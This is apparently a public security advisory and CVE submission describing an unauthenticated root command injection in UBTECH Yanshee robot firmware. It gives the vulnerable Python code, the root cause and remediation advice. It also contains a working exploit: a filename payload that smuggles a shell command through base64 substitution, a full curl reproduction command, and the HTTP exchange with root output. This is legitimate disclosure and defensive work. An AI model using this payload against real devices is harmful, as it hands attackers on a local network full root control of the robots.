# [CVE-TBD] UBTECH Yanshee v2.9.0.53 OS Command Injection

## VulDB Submission Fields

- Vendor: UBTECH
- Product: Yanshee
- Version or Commit: v2.9.0.53 (yanshee_ota_v2.9.0.53_e5b4983f24d1efab22a20a4493afdcbd.tar.gz)
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/ubtech-yanshee/01-motions-upload-filename-command-injection
- Description:

```
An OS command injection vulnerability was discovered in UBTECH Yanshee firmware v2.9.0.53. The apollo REST service, which is started by /etc/init.d/ubtedu-ros as root and listens on TCP port 9090 without authentication, exposes POST /v1/motions for uploading motion archives. post_motions() in /opt/yanshee/lib/python2.7/dist-packages/apollo/controllers/motions_controller.py validates only that the extension of the multipart filename is .zip, saves the upload as os.path.join('/tmp', file.filename), and then concatenates that same unsanitized name into os.system('unzip -o -d ' + file_dir + ' ' + full_name). Any filename containing shell metacharacters and ending in .zip is therefore executed by /bin/sh as root; because a literal slash makes file.save() fail, the payload uses command substitution to build absolute paths, for example the filename p;id>$(echo L3RtcC9wcm9vZg==|base64 -d);.zip runs id and writes the result to /tmp/proof. Reproduction: create a zip file that contains one .hts member named poc.hts, then run curl -F 'file=@poc.zip;filename="p;id>$(echo L3RtcC9wcm9vZg==|base64 -d);.zip"' http://<host>:9090/v1/motions; the service answers HTTP 200 with {"code":0,"msg":"success"} and /tmp/proof then contains uid=0(root) gid=0(root) groups=0(root). An unauthenticated attacker on the same LAN as the robot executes arbitrary commands as root. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

### Summary

The Yanshee motion-upload endpoint takes the client-supplied multipart filename,
stores the upload under `/tmp`, and then passes that filename to a shell through
`os.system()` without quoting or sanitising it. The only validation performed on
the name is an extension test. A filename that ends in `.zip` but contains a
semicolon and a redirection therefore appends an arbitrary command to the
`unzip` invocation. The apollo node runs as root, so the injected command runs
as root. No credentials are required, and the request is handled by a normal
success path that returns `{"code":0,"msg":"success"}`.

### Affected Product and Firmware

- Vendor: UBTECH Robotics
- Product: Yanshee humanoid educational robot (Raspberry Pi Compute Module 3)
- Firmware: v2.9.0.53, published as the NOOBS-style recovery/OTA package
  `yanshee_ota_v2.9.0.53_e5b4983f24d1efab22a20a4493afdcbd.tar.gz`
- Package SHA-256: `16c5cce6c3f10abf8bcd9c045f57b6dfdb1d930a63d264b59a8d8001738298c6`
- Root filesystem: Raspbian Stretch (kernel 4.14), 32-bit ARM (armv7l)
- Vulnerable component: `/opt/yanshee/lib/python2.7/dist-packages/apollo/controllers/motions_controller.py`,
  function `post_motions()`; service entry point `/opt/yanshee/lib/apollo/apollo`
- Service startup: `/etc/init.d/ubtedu-ros` runs `/opt/yanshee/setup`, which runs
  `roslaunch yanshee_launch yanshee.launch`; the `apollo` node is launched from
  `/opt/yanshee/share/apollo/launch/apollo.launch` as root
- Network exposure: TCP 9090, bound to `0.0.0.0`, Swagger basePath `/v1`,
  no `securityDefinitions` and no authentication middleware

### Vulnerability Details and Root Cause

`post_motions()` is bound to `POST /v1/motions` (multipart/form-data, field
`file`). The relevant code is:

```python
def file_check(filename, allowed_extensions):
    return '.' in filename and filename.rsplit('.', 1)[1] in allowed_extensions

def post_motions(file):
    ...
    if file and file_check(file.filename, set(['zip'])):
        full_name = os.path.join('/tmp', file.filename)
        file.save(full_name)
        rc = isZipFileNeeded(full_name)
        ...
        elif rc == 1:
            # unzip to hts
            os.system('unzip -o -d '+file_dir+' '+full_name)
        elif rc == 2:
            # unzip to layers
            os.system('unzip -o -d '+ upload_layers_dir + ' ' + full_name)
        elif rc == 3:
            # unzip to common zip
            os.system('unzip -o -d '+ upload_ucode_dir + ' ' + full_name)
```

Two properties make this exploitable:

1. `file_check()` only inspects the text after the last dot. Any name that ends
   in `.zip` passes, including names that contain `;`, `$()`, backticks, `|`,
   `>` and spaces.
2. `full_name` - `/tmp/` concatenated with the raw multipart filename - is
   interpolated into a `os.system()` command string. `os.system()` runs the
   string with `/bin/sh -c`, so shell metacharacters in the name are parsed as
   shell syntax.

`file_dir` is the ROS parameter `/apollo/path_motions`
(`/home/pi/Documents/motions/`). The upload is written to `/tmp/<filename>`
before the shell call, so the name must be a valid Linux filename. A literal
`/` cannot be used directly, because `file.save()` would then try to create the
file in a non-existent subdirectory and raise `IOError`; the payload therefore
builds absolute paths with command substitution:

```
p;id>$(echo L3RtcC9wcm9vZg==|base64 -d);.zip
```

`L3RtcC9wcm9vZg==` is base64 for `/tmp/proof`. The shell executes:

```
unzip -o -d /home/pi/Documents/motions/ /tmp/p
id> /tmp/proof
.zip                      # command not found, harmless
```

`isZipFileNeeded()` returns 1 when the uploaded archive contains a `.hts`
member whose name does not collide with an existing motion file, which selects
the `rc == 1` branch and reaches the `os.system()` call. A structurally valid
zip file with one `poc.hts` member is therefore enough.

### Vulnerable Component / Function / Call Chain

```
POST /v1/motions  (connexion -> flask -> apollo.controllers.motions_controller)
  -> post_motions(file)
     -> file_check(file.filename, set(['zip']))          # extension only
     -> full_name = os.path.join('/tmp', file.filename)  # raw name retained
     -> file.save(full_name)
     -> isZipFileNeeded(full_name)  == 1
     -> os.system('unzip -o -d ' + file_dir + ' ' + full_name)   # sink
```

### Authentication Requirements and Attack Conditions

- Authentication: none. The apollo service has no authentication layer; the
  Swagger document declares no security definitions.
- Access: any host that can reach TCP 9090 on the robot, i.e. any host on the
  same LAN or on the robot's Wi-Fi network. The service binds `0.0.0.0`.
- User interaction: none.
- Additional precondition: the uploaded body must be a valid zip archive with a
  `.hts` member, so that `isZipFileNeeded()` returns 1 (or 2/3, which reach the
  same sink).

### Proof of Concept and Reproduction

`poc.py` in this directory builds the archive and sends the multipart request.
It needs only the Python 3 standard library.

```
python3 poc.py <host> [port]
```

Equivalent single command:

```
curl -F 'file=@poc.zip;filename="p;id>$(echo L3RtcC9wcm9vZg==|base64 -d);.zip"' http://<host>:9090/v1/motions
```

where `poc.zip` is any zip archive containing a member named `poc.hts`.

Normal-input control: uploading the same archive with the filename
`mydance.zip` returns the identical `{"code":0,"msg":"success"}` response and
writes no file to `/tmp/proof`.

### Observed Results and Evidence

Request:

```
POST /v1/motions HTTP/1.1
Host: <host>:9090
Content-Type: multipart/form-data; boundary=...
Content-Disposition: form-data; name="file"; filename="p;id>$(echo L3RtcC9wcm9vZg==|base64 -d);.zip"
```

Response:

```
HTTP/1.1 200 OK
{"code": 0, "data": "{}", "msg": "success"}
```

`/tmp/proof` on the robot then contains:

```
uid=0(root) gid=0(root) groups=0(root)
```

The command runs with the credentials of the apollo ROS node, which is started
by the root-owned init script `/etc/init.d/ubtedu-ros` (`Uid: 0 0 0 0`).

### Security Impact

An unauthenticated attacker on the robot's LAN executes arbitrary commands as
root. This gives full control of the robot: reading and modifying any file,
installing persistent access, disabling the robot, or using it as a foothold on
the network. The injected command runs synchronously inside the HTTP request,
and the endpoint still returns a normal success response.

### CWE and CVSS Vector

- CWE-78: Improper Neutralization of Special Elements used in an OS Command
  ('OS Command Injection')
- CVSS 3.1: `AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` (8.8)

### Related CVEs / Novelty Analysis

Searches of the NVD CVE API (`keywordSearch` for `Yanshee`, `UBTECH`,
`Ubtech Robotics`, `yanshee robot`, `apollo 9090`), GitHub, and general web
searches for Yanshee security advisories returned no CVE, advisory, or public
report for this product or for this code path. The defect is a plain
unsanitised shell command built from an HTTP-supplied filename, independent of
any previously published issue. The same firmware also contains a distinct
path-traversal defect in the photo-deletion and file-upload handlers (separate
submissions).

### Suggested Remediation

- Do not build shell command strings from request data. Replace `os.system()`
  with an argv-style call (`subprocess.call(['unzip', '-o', '-d', file_dir,
  full_name])`).
- Sanitise uploaded filenames with `werkzeug.utils.secure_filename()` and reject
  anything that is not `[A-Za-z0-9._-]`, as the sibling media handler already
  intends to do.
- Store uploads under a per-request temporary directory and verify that the
  resolved path stays inside it (`os.path.realpath` prefix check).
- Run the apollo service as an unprivileged user instead of root.

### Disclosure Status

Reported to the vendor through the coordinated disclosure process; CVE ID requested (`CVE-TBD`). This directory is the public advisory.
